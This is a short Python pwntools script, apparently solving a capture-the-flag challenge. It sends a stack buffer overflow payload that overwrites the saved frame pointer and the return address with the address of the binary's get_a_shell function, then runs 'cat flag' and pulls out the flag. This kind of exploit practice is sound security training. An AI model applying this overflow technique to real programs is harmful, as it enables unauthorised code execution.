#!/usr/bin/env python

import sys, re
from pwn import *


if len(sys.argv) == 2:
    prog = sys.argv[1]
else:
    prog=os.path.basename(os.getcwd())

context.terminal = ["tmux", "splitw", "-h"]

e = ELF(prog)

p = process(prog)

# exploit the program!

# 24 bytes of padding, then 'abcd' (0x64636261), followed by 'efgh' (0x68676665)
# , more padding to fill and overwrite EBP, and finally the address of get_a_shell to overwrite

addr_get_a_shell = p32(e.symbols['get_a_shell'])

buf = p.recvline()

p.sendline(24 * b"A" + b"abcd" + b"efgh" + b"BBBBCCCC"+ addr_get_a_shell)

# get the flag
# p.interactive()
sleep(0.5)
p.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', p.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag)
